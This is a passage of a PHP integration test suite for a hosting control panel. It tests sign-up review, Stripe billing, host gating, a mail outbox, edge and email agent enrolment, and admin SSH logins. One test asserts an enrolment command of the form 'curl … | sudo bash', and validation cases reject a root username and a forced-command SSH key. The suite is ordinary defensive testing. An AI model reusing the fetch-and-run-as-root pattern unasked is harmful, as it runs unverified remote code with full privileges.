        $signup->start(['email' => 'bacs-serve@example.test'] + $form, '198.51.100.7');
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $signup->start(['email' => 'other@example.test'] + $form, '198.51.100.7'), 'per_ip_per_day');
        preg_match('#t=([0-9a-f]{64})#', end($mails)['text'], $m2);

        // 6. Checkout, paid by card: the account opens at once and they're welcomed. Admins are told.
        $fake->subscriptions['sub_901'] = ['id' => 'sub_901', 'customer' => $user['stripe_customer_id'], 'status' => 'active', 'items' => ['data' => []]];
        $billing->handleEvent(FakeStripe::event('checkout.session.completed', ['mode' => 'subscription', 'subscription' => 'sub_901', 'customer' => $user['stripe_customer_id'], 'client_reference_id' => (string) $user['id'], 'payment_status' => 'paid']));
        $now = $db->first('SELECT * FROM users WHERE id = ?', [$user['id']]);
        assert_same(['open', 'sub_901'], [$now['signup_status'], $now['stripe_subscription_id']]);
        $welcome = end($mails);
        assert_true(str_contains($welcome['subject'], 'account is open') && $welcome['to'] === 'self-serve@example.test', json_encode($welcome));
        $alert = array_values(array_filter((new \ManageHost\Alerts\Alerts($db))->events(time()), fn ($a) => $a['key'] === "signup.open:{$user['id']}"));
        assert_same(1, count($alert));
        assert_true(str_contains($alert[0]['subject'], 'Self Serve Ltd (Production)'), json_encode($alert[0]));
        $count = count($mails);
        $billing->handleEvent(FakeStripe::event('invoice.paid', ['id' => 'in_self1', 'customer' => $user['stripe_customer_id']]));
        assert_same($count, count($mails), 'welcomed once');

        // 7. Bacs: checkout finishes unpaid, so the account stays closed until the invoice is paid days later.
        $bacs = $signup->confirm($m2[1], $billing);
        $fake->subscriptions['sub_902'] = ['id' => 'sub_902', 'customer' => $bacs['stripe_customer_id'], 'status' => 'active', 'items' => ['data' => []]];
        $billing->handleEvent(FakeStripe::event('checkout.session.completed', ['mode' => 'subscription', 'subscription' => 'sub_902', 'customer' => $bacs['stripe_customer_id'], 'client_reference_id' => (string) $bacs['id'], 'payment_status' => 'unpaid']));
        assert_same('awaiting_payment', $db->scalar('SELECT signup_status FROM users WHERE id = ?', [$bacs['id']]));
        $billing->handleEvent(FakeStripe::event('invoice.payment_failed', ['id' => 'in_bacs0', 'customer' => $bacs['stripe_customer_id'], 'amount_due' => 71400]));
        assert_same('awaiting_payment', $db->scalar('SELECT signup_status FROM users WHERE id = ?', [$bacs['id']]), 'a failed first payment opens nothing');
        $billing->handleEvent(FakeStripe::event('invoice.paid', ['id' => 'in_bacs1', 'customer' => $bacs['stripe_customer_id']]));
        assert_same('open', $db->scalar('SELECT signup_status FROM users WHERE id = ?', [$bacs['id']]));

        // 8. An admin-made customer is never affected by any of this.
        assert_true(!$signup->open(['id' => 1, 'signup_status' => null, 'email' => 'x', 'name' => 'x']));

        // 9. What a closed account can reach.
        foreach (['/billing', '/billing/checkout', '/billing/portal', '/account', '/account/password', '/logout', '/confirm'] as $p) {
            assert_true(\ManageHost\Core\App::awaitingAllows($p), $p);
        }
        foreach (['/', '/sites', '/sites/new', '/databases', '/billingx'] as $p) {
            assert_true(!\ManageHost\Core\App::awaitingAllows($p), $p);
        }

        // 10. The gate: closed to the world by default; with customers_anywhere, sign-up is reachable from anywhere
        //     but admin pages and admin accounts still aren't.
        $outside = fn (string $path) => \ManageHost\Core\App::handle(new \ManageHost\Core\Request('GET', $path, [], [], ['REMOTE_ADDR' => '81.2.69.5']));
        $gated = Config::merge(Config::all(), ['panel' => ['allowed_ips' => ['203.0.113.7']]]);
        Config::set($gated);
        assert_same(404, $outside('/signup')->status);
        assert_same(404, $outside('/login')->status);
        Config::set(Config::merge($gated, ['panel' => ['customers_anywhere' => true]]));
        assert_same(200, $outside('/signup')->status);
        assert_same(200, $outside('/login')->status);
        assert_same(404, $outside('/servers')->status, 'admin pages stay hidden');
        assert_same(404, $outside('/settings')->status);
        $admin = ['role' => 'admin'];
        assert_true(!\ManageHost\Security\PanelGate::staffMaySignIn($admin, '81.2.69.5', []), 'an admin outside the gate');
        assert_true(\ManageHost\Security\PanelGate::staffMaySignIn($admin, '203.0.113.7', []));
        assert_true(\ManageHost\Security\PanelGate::staffMaySignIn(['role' => 'customer'], '81.2.69.5', []));
        Config::set(Config::merge($gated, ['panel' => ['customers_anywhere' => true], 'billing' => ['signup' => ['enabled' => false]]]));
        assert_same(404, $outside('/signup')->status, 'sign-up off');

        // 11. Old sign-ups are cleared after a week.
        assert_true(\ManageHost\Billing\Signup::prune($db, time() + 8 * 86400) >= 3);
    } finally {
        Config::set($saved);
        $cleanup();
    }
});

test('integration: sign-ups wait for an admin, and customers use their own address outside the gate', function () {
    $db = Itest::$db;
    $saved = Config::all();
    $savedServer = $_SERVER;
    Config::set(Config::merge($saved, [
        'billing' => ['enabled' => true, 'email_failed_payments' => false, 'stripe' => ['secret_key' => 'rk_test_fake', 'webhook_secret' => 'whsec_test'], 'signup' => ['enabled' => true, 'per_ip_per_day' => 5, 'review' => true]],
        'mail' => ['ghostparse' => ['api_key' => 'gp_test']], 'alerts' => ['from' => 'panel@example.test'],
        'app' => ['panel_domain' => 'panel.example.test'],
        'panel' => ['customer_host' => 'my.example.test'],
    ]));
    $mails = [];
    $signup = new \ManageHost\Billing\Signup($db, function (string $to, string $subject, string $text, string $key) use (&$mails): void {
        $mails[] = compact('to', 'subject', 'text', 'key');
    });
    $fake = new FakeStripe();
    $billing = new \ManageHost\Billing\Billing($db, $fake->client(), null, $signup);
    $form = ['name' => 'Rey View', 'company' => 'Review Ltd', 'email' => 'review@example.test', 'password' => 'correct horse battery', 'plan' => 'production', 'terms' => true, 'country' => 'GB'];
    $cleanup = function () use ($db): void {
        $db->query("DELETE FROM signups WHERE email LIKE '%@example.test' OR ip IN ('198.51.100.9','198.51.100.10')");
        foreach ($db->all("SELECT id FROM users WHERE email IN ('review@example.test','declined@example.test')") as $u) {
            $db->query('DELETE FROM billing_events WHERE user_id = ?', [$u['id']]);
            $db->query('DELETE FROM users WHERE id = ?', [$u['id']]);
        }
    };
    $cleanup();
    $token = static function (array $mail): string {
        assert_true(preg_match('#https://my\.example\.test/signup/verify\?t=([0-9a-f]{64})#', $mail['text'], $m) === 1, 'links go to the customers\' address: ' . $mail['text']);
        return $m[1];
    };
    $admin = ['id' => null, 'role' => 'admin'];
    try {
        // 1. Confirming the email doesn't make an account: it waits for an admin, who is alerted.
        $signup->start($form, '198.51.100.9');
        assert_same(null, $signup->confirm($token($mails[0]), $billing));
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM users WHERE email = 'review@example.test'"));
        $waiting = array_values(array_filter($signup->waiting(), fn ($w) => $w['email'] === 'review@example.test'));
        assert_same(1, count($waiting));
        assert_same(['GB', []], [$waiting[0]['country'], $waiting[0]['notes']]);
        $id = (int) $waiting[0]['id'];
        $alert = array_values(array_filter((new \ManageHost\Alerts\Alerts($db))->events(time()), fn ($a) => $a['key'] === "signup.review:{$id}"));
        assert_same(1, count($alert));
        assert_true(str_contains($alert[0]['subject'], 'Review Ltd (' . \ManageHost\Billing\Catalogue::PLANS['production']['name'] . ')'), json_encode($alert[0]));

        // 2. Approving makes the closed account and emails a sign-in link on the customers' address. Once only.
        $user = $signup->approve($id, $admin, $billing);
        assert_same(['customer', 'awaiting_payment', 'production'], [$user['role'], $user['signup_status'], $user['billing_plan']]);
        assert_true(password_verify('correct horse battery', (string) $user['password_hash']), 'their own password');
        $ready = end($mails);
        assert_true(str_contains($ready['subject'], 'ready') && str_contains($ready['text'], 'https://my.example.test/login'), json_encode($ready));
        assert_same(['approved', (int) $user['id'], ''], array_map(fn ($v) => is_numeric($v) ? (int) $v : $v, array_values($db->first('SELECT decision, user_id, password_hash FROM signups WHERE id = ?', [$id]))));
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $signup->approve($id, $admin, $billing), 'approved once');
        assert_same([], array_values(array_filter($signup->waiting(), fn ($w) => $w['email'] === 'review@example.test')));

        // 3. Declining tells them and keeps the request, so a repeat is flagged.
        $signup->start(['email' => 'declined@example.test', 'company' => ''] + $form, '198.51.100.10');
        assert_same(null, $signup->confirm($token(end($mails)), $billing));
        $d = (int) $db->scalar("SELECT id FROM signups WHERE email = 'declined@example.test' AND confirmed_at IS NOT NULL");
        $signup->decline($d, $admin);
        assert_true(str_contains(end($mails)['text'], 'aren\'t able to open an account'), end($mails)['text']);
        assert_same(['declined', ''], array_values($db->first('SELECT decision, password_hash FROM signups WHERE id = ?', [$d])));
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM users WHERE email = 'declined@example.test'"));
        $signup->start(['email' => 'declined@example.test', 'company' => ''] + $form, '198.51.100.10');
        $signup->confirm($token(end($mails)), $billing);
        $again = array_values(array_filter($signup->waiting(), fn ($w) => $w['email'] === 'declined@example.test'))[0];
        assert_true((bool) preg_grep('/^Declined before/', $again['notes']), json_encode($again['notes']));
        assert_true(in_array('No company given.', $again['notes'], true));

        // 4. Waiting sign-ups aren't pruned; decided ones go after 90 days.
        \ManageHost\Billing\Signup::prune($db, time() + 30 * 86400);
        assert_same(1, (int) $db->scalar('SELECT COUNT(*) FROM signups WHERE id = ?', [$again['id']]));
        assert_same(1, (int) $db->scalar('SELECT COUNT(*) FROM signups WHERE id = ?', [$d]));
        \ManageHost\Billing\Signup::prune($db, time() + 91 * 86400);
        assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM signups WHERE id = ?', [$d]));

        // 5. The customers' address: outside the gate, customer pages only. Machines and admins only on the panel's.
        Config::set(Config::merge(Config::all(), ['panel' => ['allowed_ips' => ['203.0.113.7']]]));
        $get = fn (string $path, string $host, string $ip = '81.2.69.5') => \ManageHost\Core\App::handle(new \ManageHost\Core\Request('GET', $path, [], [], ['REMOTE_ADDR' => $ip, 'HTTP_HOST' => $host]));
        assert_same(200, $get('/signup', 'my.example.test')->status);
        assert_same(200, $get('/login', 'my.example.test')->status);
        assert_same(200, $get('/login', 'MY.example.test:443')->status, 'case and port');
        assert_same(404, $get('/login', 'panel.example.test')->status, 'the panel itself stays gated');
        assert_same(404, $get('/servers', 'my.example.test')->status, 'admin pages');
        assert_same(404, $get('/customers/signups', 'my.example.test', '203.0.113.7')->status, 'admin pages, even from inside the gate');
        assert_same(404, $get('/edge/v1/config', 'my.example.test')->status, 'machine routes');
        assert_same(404, $get('/imports/1/download', 'my.example.test')->status);
        assert_true($get('/public/attack-stats', 'my.example.test')->status !== 404, 'the website\'s figures answer on both');
        assert_true(!\ManageHost\Security\PanelGate::staffMaySignIn(['role' => 'admin'], '203.0.113.7', ['HTTP_HOST' => 'my.example.test']), 'no admin sign-in there');
        assert_true(\ManageHost\Security\PanelGate::staffMaySignIn(['role' => 'admin'], '203.0.113.7', ['HTTP_HOST' => 'panel.example.test']));
        assert_true(\ManageHost\Security\PanelGate::staffMaySignIn(['role' => 'customer'], '81.2.69.5', ['HTTP_HOST' => 'my.example.test']));
        assert_same('https://my.example.test/billing', \ManageHost\Billing\Billing::panelUrl('/billing'), 'Stripe sends them back there');
        $_SERVER['HTTP_HOST'] = 'my.example.test';
        assert_same('my.example.test', \ManageHost\Core\WebAuthn::fromConfig()->rpId, 'their passkeys belong to their address');
        $_SERVER['HTTP_HOST'] = 'panel.example.test';
        assert_same('panel.example.test', \ManageHost\Core\WebAuthn::fromConfig()->rpId);
        Config::set(Config::merge(Config::all(), ['panel' => ['customer_host' => 'panel.example.test']]));
        assert_same('', \ManageHost\Security\CustomerHost::host(), 'never the panel\'s own address');
    } finally {
        $_SERVER = $savedServer;
        Config::set($saved);
        $cleanup();
    }
});

test('integration: the web process queues email for the worker, which sends it with the key from secrets.php', function () {
    $db = Itest::$db;
    $saved = Config::all();
    $db->query("DELETE FROM mail_outbox WHERE subject LIKE 'Outbox test%'");
    Config::set(Config::merge($saved, ['alerts' => ['from' => 'panel@example.test'], 'mail' => ['ghostparse' => ['api_key' => '']]]));
    Config::$secretsHiddenForTest = true;
    try {
        // 1. The web process: no key, but mail still counts as set up, and sending queues it.
        assert_true(\ManageHost\Mail\GhostParse::configured(), 'the key is in secrets.php, out of sight');
        $id = \ManageHost\Mail\GhostParse::fromConfig()->send('panel@example.test', 'X', ['a@example.test'], 'Outbox test 1', 'text', '<p>html</p>', 'outbox-test-1');
        assert_true(str_starts_with($id, 'queued:'), $id);
        assert_same($id, \ManageHost\Mail\GhostParse::fromConfig()->send('panel@example.test', 'X', ['a@example.test'], 'Outbox test 1', 'text', '<p>html</p>', 'outbox-test-1'), 'once per key');
        \ManageHost\Mail\GhostParse::fromConfig()->send('panel@example.test', 'X', ['b@example.test'], 'Outbox test 2', 'text', '<p>html</p>', 'outbox-test-2');
        assert_same(2, (int) $db->scalar("SELECT COUNT(*) FROM mail_outbox WHERE subject LIKE 'Outbox test%' AND status = 'queued'"));

        // 2. The worker has the key: it sends them. GhostParse refusing one marks it failed; being down leaves it queued.
        Config::$secretsHiddenForTest = false;
        Config::set(Config::merge(Config::all(), ['mail' => ['ghostparse' => ['api_key' => 'gp_test']]]));
        $calls = [];
        $down = fn () => [503, '{"message":"down"}'];
        assert_same(0, \ManageHost\Mail\Outbox::flush($db, $down));
        assert_same(2, (int) $db->scalar("SELECT COUNT(*) FROM mail_outbox WHERE subject LIKE 'Outbox test%' AND status = 'queued'"), 'kept for next minute');
        $ok = function (string $m, string $url, array $headers, string $body) use (&$calls): array {
            $calls[] = json_decode($body, true) + ['auth' => $headers[0]];
            return str_contains($body, 'b@example.test') ? [422, '{"message":"bad"}'] : [200, '{"id":"m1"}'];
        };
        assert_same(1, \ManageHost\Mail\Outbox::flush($db, $ok));
        assert_same('Authorization: Bearer gp_test', $calls[0]['auth']);
        assert_same(['a@example.test'], $calls[0]['to']);
        assert_same(['sent', ''], array_values($db->first("SELECT status, html_body FROM mail_outbox WHERE subject = 'Outbox test 1'")));
        assert_same('failed', $db->scalar("SELECT status FROM mail_outbox WHERE subject = 'Outbox test 2'"));
        assert_same(0, \ManageHost\Mail\Outbox::flush($db, $ok), 'nothing left');

        // 3. Old ones go.
        \ManageHost\Mail\Outbox::prune($db, time() + 31 * 86400);
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM mail_outbox WHERE subject LIKE 'Outbox test%'"));
    } finally {
        Config::$secretsHiddenForTest = null;
        Config::set($saved);
        $db->query("DELETE FROM mail_outbox WHERE subject LIKE 'Outbox test%'");
    }
});

test('integration: an edge server takes on the ManageHost agent in place, and its security updates are turned on', function () {
    $db = Itest::$db;
    $sys = new \ManageHost\Provisioning\System();
    $db->query("DELETE FROM edge_nodes WHERE name = 'edge-agent-test'");
    $saved = \ManageHost\Core\Config::all();
    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($saved, ['cluster' => ['db_host' => '127.0.0.1', 'db_require_tls' => true], 'paths' => ['enrol' => '/srv/mh-test/enrol']]));
    $edgeId = (int) $db->insert('edge_nodes', ['name' => 'edge-agent-test', 'ipv4' => '198.51.100.77', 'node_key' => str_repeat('a', 64), 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
    $serverId = null;
    try {
        // 1. On control: a server row linked to the edge, database access for its address, a package, one command.
        $r = (new \ManageHost\Nodes\AgentEnrol($db, $sys, Itest::$root))->edge('edge-agent-test');
        $serverId = $r['server_id'];
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$serverId]);
        assert_same(['edge', 'node', 'pending', 'enrolling', 0, '198.51.100.77'], [$s['kind'], $s['role'], $s['status'], $s['provider_state'], (int) $s['auto_reboot'], $s['public_ipv4']]);
        assert_same($serverId, (int) $db->scalar('SELECT server_id FROM edge_nodes WHERE id = ?', [$edgeId]));
        assert_same(1, (int) Itest::$root->query("SELECT COUNT(*) FROM mysql.user WHERE user = 'mh_node_{$serverId}' AND host = '198.51.100.77'")->fetchColumn());
        assert_true(preg_match('#^curl -fsS \'https://[^/]+/enrol/' . $serverId . '/([0-9a-f]{48})/agent\' \| sudo bash$#', $r['command'], $m) === 1, $r['command']);
        $token = $m[1];

        // 2. The edge's endpoints: its address only, the script, the package (with the edge installer), the bundle (kind edge, no secret).
        $enrol = new \ManageHost\Cloud\Enrolment($db);
        $status = fn (callable $fn) => (function () use ($fn) { try { $fn(); return 200; } catch (\ManageHost\Core\HttpException $e) { return $e->status; } })();
        assert_same(403, $status(fn () => $enrol->agentScript($serverId, $token, '203.0.113.9')));
        $script = $enrol->agentScript($serverId, $token, '198.51.100.77');
        assert_true(str_contains($script, 'installer/edge-agent.sh --join=') && str_contains($script, '--register=') && !str_contains($script, 'restart wildye-firewall'), $script);
        file_put_contents('/srv/mh-test/edge-agent.tgz', $enrol->package($serverId, $token, '198.51.100.77'));
        $list = (string) shell_exec('tar -tzf /srv/mh-test/edge-agent.tgz');
        assert_true(str_contains($list, './installer/edge-agent.sh') && str_contains($list, './installer/templates/managehost-edge-agent.service'), 'edge installer in the package');
        $bundle = json_decode(base64_decode($enrol->bundle($serverId, $token, '198.51.100.77')), true);
        assert_same(['edge', null, true], [$bundle['kind'], $bundle['db']['password'], $bundle['db']['password_from_token']]);
        $cfg = \ManageHost\Nodes\NodeManager::configFromBundle($enrol->bundle($serverId, $token, '198.51.100.77'), '/tmp/ca.pem', '/tmp/node.key', [], $token);
        assert_true(str_contains($cfg['config'], "'kind' => 'edge'"), 'the agent knows it is on an edge');

        // 3. It registers its key: approved, token spent, no longer enrolling.
        $key = base64_encode(sodium_crypto_box_publickey(sodium_crypto_box_keypair()));
        $enrol->register($serverId, $token, '198.51.100.77', $key);
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$serverId]);
        assert_same(['active', $key, null, null], [$s['status'], $s['public_key'], $s['provider_state'], $s['enrol_token_hash']]);
        assert_same(404, $status(fn () => $enrol->agentScript($serverId, $token, '198.51.100.77')), 'the token works once');
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => (new \ManageHost\Nodes\AgentEnrol($db, $sys, Itest::$root))->edge('edge-agent-test'), 'already has the agent');
        // Updating the agent later: one command again, its key and access untouched, the token spent when it reports back.
        $key = $db->scalar('SELECT public_key FROM servers WHERE id = ?', [$serverId]);
        $u = (new \ManageHost\Nodes\AgentEnrol($db, $sys, Itest::$root))->update('edge-agent-test', 'edge');
        assert_true(preg_match('#/enrol/' . $serverId . '/([0-9a-f]{48})/agent\' \| sudo bash$#', $u['command'], $um) === 1, $u['command']);
        assert_same(403, $status(fn () => $enrol->agentScript($serverId, $um[1], '203.0.113.9')));
        $upd = $enrol->agentScript($serverId, $um[1], '198.51.100.77');
        assert_true(str_contains($upd, 'installer/edge-agent.sh --update') && str_contains($upd, '/updated') && !str_contains($upd, '--join') && !str_contains($upd, 'systemctl restart wildye'), $upd);
        assert_true(is_file('/srv/mh-test/enrol/' . $serverId . '.tar.gz') && strlen($enrol->package($serverId, $um[1], '198.51.100.77')) > 1000, 'the code is served');
        assert_same(404, $status(fn () => $enrol->bundle($serverId, 'f' . substr($um[1], 1), '198.51.100.77')));
        $enrol->updated($serverId, $um[1], '198.51.100.77');
        assert_same([null, null, 'active', $key], array_values($db->first('SELECT provider_state, enrol_token_hash, status, public_key FROM servers WHERE id = ?', [$serverId])));
        assert_same(404, $status(fn () => $enrol->agentScript($serverId, $um[1], '198.51.100.77')), 'spent');
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => (new \ManageHost\Nodes\AgentEnrol($db, $sys, Itest::$root))->update('nope', 'edge'), 'No edge server');

        // 4. Edges get only their own jobs: logins and OS updates, never site work, scans or backups.
        $logins = new \ManageHost\Security\ServerLogins($db);
        $db->query('UPDATE servers SET logins_hash = NULL');
        $logins->sync(new \ManageHost\Services\JobQueue($db));
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'server.logins' AND server_id = ?", [$serverId]), 'logins reach the edge');
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM servers WHERE id = ? AND kind = 'web'", [$serverId]));

        // 5. The agent on the edge: checks, and security updates turned back on when they were off.
        $apt = '/srv/mh-test/edge-apt';
        @mkdir($apt, 0755, true);
        array_map('unlink', glob("{$apt}/*") ?: []);
        file_put_contents("{$apt}/10periodic", "APT::Periodic::Update-Package-Lists \"0\";\n");
        $ran = [];
        $exec = function (array $cmd) use (&$ran): array {
            $ran[] = implode(' ', $cmd);
            return match ($cmd[0]) {
                'wfw' => [0, "wfw 1.9.0 (abc)\n"],
                'nft' => [0, "table inet wfw {\n chain input {\n"],
                'systemctl' => $cmd[1] === 'show' ? [0, str_starts_with($cmd[2], 'wildye-firewall.service') ? "LoadState=loaded\nActiveState=failed\n" : "LoadState=loaded\nActiveState=active\n"] : [0, ''],
                'dpkg-query' => [0, 'install ok installed'],
                default => [0, ''],
            };
        };
        $agent = new \ManageHost\Edge\EdgeAgent($db, $sys, $serverId, $exec, '/srv/mh-test/edge-agent-state', $apt, '/nonexistent/uu.log');
        $st = $agent->check(time());
        assert_same(['wfw 1.9.0 (abc)', true, true, true], [$st['version'], $st['rules'], $st['auto_updates']['on'], $st['auto_updates']['fixed']]);
        assert_true(str_contains((string) file_get_contents("{$apt}/20auto-upgrades"), 'APT::Periodic::Unattended-Upgrade "1";'));
        assert_true(in_array('systemctl enable --now apt-daily.timer apt-daily-upgrade.timer', $ran, true));
        assert_same(false, $agent->check(time())['auto_updates']['fixed'], 'once on, left alone');
        $problems = \ManageHost\Edge\EdgeAgent::problems($st, 'edge-agent-test', time());
        assert_same(['edge.service:wildye-firewall'], array_column($problems, 'key'));
        assert_same('critical', $problems[0]['severity']);
        // A later file turning them off again counts as off.
        file_put_contents("{$apt}/99off", "APT::Periodic::Unattended-Upgrade \"0\";\n");
        $off = (new \ManageHost\Edge\EdgeAgent($db, $sys, $serverId, fn () => [1, ''], '/srv/mh-test/edge-agent-state', '/nonexistent-dir', '/nonexistent/uu.log'))->autoUpdates();
        assert_same([false, false], [$off['on'], $off['fixed']], 'cannot write: reported off');
        assert_same(['edge.auto_updates'], array_column(\ManageHost\Edge\EdgeAgent::problems(['auto_updates' => $off], 'e', time()), 'key'));

        // Jobs: its own run; anything else is refused; patches never reboot.
        $q = new \ManageHost\Services\JobQueue($db);
        $bad = $q->dispatch('site.vhost', ['site_id' => 1], null, null, null, $serverId);
        $agent->process($q, $db->first('SELECT * FROM jobs WHERE id = ?', [$bad]) + ['payload' => ['site_id' => 1]]);
        assert_same('failed', $db->scalar('SELECT status FROM jobs WHERE id = ?', [$bad]));
        assert_true(str_contains((string) $db->scalar('SELECT log FROM jobs WHERE id = ?', [$bad]), "can't run on an edge server"));
        // mh db-tls setup reaches the edges too: the check runs here (and refuses what isn't a CA).
        $tlsJob = $q->dispatch('node.db_tls', ['ca' => 'nope'], null, null, null, $serverId);
        $agent->process($q, $db->first('SELECT * FROM jobs WHERE id = ?', [$tlsJob]) + ['payload' => ['ca' => 'nope']]);
        assert_true(str_contains((string) $db->scalar('SELECT log FROM jobs WHERE id = ?', [$tlsJob]), 'not a CA certificate'), (string) $db->scalar('SELECT log FROM jobs WHERE id = ?', [$tlsJob]));
        assert_true(in_array('node.db_tls', \ManageHost\Email\EmailAgent::JOBS, true), 'and to the email server');

        // The email server (GhostParse) joins the same way, with its own installer, and takes the logins too.
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => (new \ManageHost\Nodes\AgentEnrol($db, $sys, Itest::$root))->email('mail-agent-test'), 'a new one needs its address');
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => (new \ManageHost\Nodes\AgentEnrol($db, $sys, Itest::$root))->email('mail-agent-test', '198.51.100.88,nope'), 'every address is checked');
        // It has two addresses of each kind, and may send from any of them.
        $e = (new \ManageHost\Nodes\AgentEnrol($db, $sys, Itest::$root))->email('mail-agent-test', '198.51.100.88, 198.51.100.89', '2001:db8::88,2001:db8::89');
        $mailId = $e['server_id'];
        assert_same(['email', 'pending', 0, '198.51.100.88', '2001:db8::88', '198.51.100.89,2001:db8::89'], array_values($db->first('SELECT kind, status, auto_reboot, public_ipv4, public_ipv6, extra_ips FROM servers WHERE id = ?', [$mailId])));
        $hosts = Itest::$root->query("SELECT host FROM mysql.user WHERE user = 'mh_node_{$mailId}' ORDER BY host")->fetchAll(\PDO::FETCH_COLUMN);
        assert_same(['198.51.100.88', '198.51.100.89', '2001:db8::89'], $hosts, 'the database account for each address it may send from');
        preg_match('#/enrol/' . $mailId . '/([0-9a-f]{48})/agent#', $e['command'], $mm);
        assert_same(403, $status(fn () => $enrol->agentScript($mailId, $mm[1], '198.51.100.90')));
        assert_true(str_contains($enrol->agentScript($mailId, $mm[1], '2001:db8::89'), 'email-agent.sh'), 'its second IPv6 address is let in');
        $mailScript = $enrol->agentScript($mailId, $mm[1], '198.51.100.89');
        assert_true(str_contains($mailScript, 'installer/email-agent.sh --join=') && str_contains($mailScript, 'emailparser') && !str_contains($mailScript, 'systemctl restart'), $mailScript);
        assert_same('email', json_decode(base64_decode($enrol->bundle($mailId, $mm[1], '198.51.100.88')), true)['kind']);
        $enrol->register($mailId, $mm[1], '198.51.100.88', base64_encode(sodium_crypto_box_publickey(sodium_crypto_box_keypair())));
        assert_same(['active', null], array_values($db->first('SELECT status, provider_state FROM servers WHERE id = ?', [$mailId])));
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => (new \ManageHost\Nodes\AgentEnrol($db, $sys, Itest::$root))->email('edge-agent-test'), 'not an email server');
        assert_true(in_array('server.logins', \ManageHost\Email\EmailAgent::JOBS, true), 'the email agent takes administrators\' logins');
        $db->query('UPDATE servers SET logins_hash = NULL');
        $logins->sync(new \ManageHost\Services\JobQueue($db));
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'server.logins' AND server_id = ?", [$mailId]), 'logins reach the email server');
        (new \ManageHost\Nodes\NodeAccess(Itest::$root, (string) \ManageHost\Core\Config::get('db.name')))->revoke($mailId);
        $db->query('DELETE FROM jobs WHERE server_id = ?', [$mailId]);
        $db->query('DELETE FROM servers WHERE id = ?', [$mailId]);

        // 6. Retired edge: its agent is retired too, for the worker to take away its database access.
        $db->insert('edge_nodes', ['name' => 'edge-agent-other', 'ipv4' => '198.51.100.78', 'node_key' => str_repeat('b', 64), 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
        (new \ManageHost\Edge\EdgeNodes($db))->setStatus($edgeId, 'retired');
        assert_same(['retired', null, 'revoking'], array_values($db->first('SELECT status, public_key, provider_state FROM servers WHERE id = ?', [$serverId])));
    } finally {
        $db->query("DELETE FROM jobs WHERE server_id = ? OR type = 'server.logins'", [$serverId ?? 0]);
        $db->query('UPDATE servers SET logins_hash = NULL');
        $db->query("DELETE FROM edge_nodes WHERE name IN ('edge-agent-test', 'edge-agent-other')");
        if ($serverId !== null) {
            (new \ManageHost\Nodes\NodeAccess(Itest::$root, (string) \ManageHost\Core\Config::get('db.name')))->revoke($serverId);
            $db->query('DELETE FROM servers WHERE id = ?', [$serverId]);
            @unlink(\ManageHost\Cloud\CloudNodes::enrolDir() . "/{$serverId}.tar.gz");
            @unlink(\ManageHost\Cloud\CloudNodes::enrolDir() . "/{$serverId}.bundle");
        }
        \ManageHost\Core\Config::set($saved);
    }
});

test('integration: an administrator\'s Linux login and keys reach every server, and are locked when removed', function () {
    $db = Itest::$db;
    $sys = new \ManageHost\Provisioning\System();
    $cleanup = function () use ($db, $sys): void {
        foreach (['mhtadmin', 'mhtother'] as $u) {
            $sys->run(['userdel', '--remove', $u], false);
        }
        @unlink('/etc/sudoers.d/managehost-admins');
        $db->query("DELETE FROM users WHERE email = 'logins@example.test'");
    };
    $cleanup();
    $admin = (int) $db->insert('users', ['name' => 'Login Admin', 'email' => 'logins@example.test', 'password_hash' => 'x', 'role' => 'admin', 'is_active' => 1, 'created_at' => gmdate('Y-m-d H:i:s')]);
    $user = $db->first('SELECT * FROM users WHERE id = ?', [$admin]);
    $key1 = \ManageHost\Core\SshKey::generateEd25519('one@laptop')['public'];
    $key2 = \ManageHost\Core\SshKey::generateEd25519('two@phone')['public'];
    $logins = new \ManageHost\Security\ServerLogins($db);
    $jobs = new \ManageHost\Services\JobQueue($db);
    try {
        // 1. What can't be saved.
        foreach ([['root', $key1, 'unix_user'], ['Bad Name', $key1, 'unix_user'], ['mh-thing', $key1, 'unix_user'], ['mhtadmin', '', 'ssh_keys'], ['mhtadmin', "ssh-rsa AAAA nope", 'ssh_keys'], ['mhtadmin', 'command="x" ' . $key1, 'ssh_keys']] as [$name, $keys, $field]) {
            $e = assert_throws(\ManageHost\Core\ValidationException::class, fn () => $logins->save($user, $name, $keys, $jobs));
            assert_true(isset($e->errors[$field]), "{$name}: " . json_encode($e->errors));
        }
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $logins->save(['id' => 1, 'role' => 'customer'], 'mhtadmin', $key1, $jobs), 'admins only');

        // 2. Saving sends the set to every server once; switching the admin off sends it again without them.
        $logins->save($user, 'MhtAdmin', "{$key1}\n\n# a comment\n{$key2}\n{$key1}", $jobs);
        assert_same('mhtadmin', $db->scalar('SELECT unix_user FROM users WHERE id = ?', [$admin]));
        assert_same(2, count($logins->keys($admin)), 'duplicates and comments dropped');
        $mine = array_values(array_filter($logins->desired(), fn ($u) => $u['name'] === 'mhtadmin'));
        assert_same(2, count($mine[0]['keys']));
        $servers = (int) $db->scalar("SELECT COUNT(*) FROM servers WHERE status = 'active' AND (role = 'control' OR public_key IS NOT NULL)");
        assert_true($servers >= 1);
        assert_same($servers, (int) $db->scalar("SELECT COUNT(DISTINCT server_id) FROM jobs WHERE type = 'server.logins' AND status = 'queued'"));
        assert_same(0, $logins->sync($jobs), 'nothing new');
        $db->update('users', ['is_active' => 0], 'id = ?', [$admin]);
        assert_same($servers, $logins->sync($jobs), 'a switched-off admin is taken off');
        $db->update('users', ['is_active' => 1], 'id = ?', [$admin]);
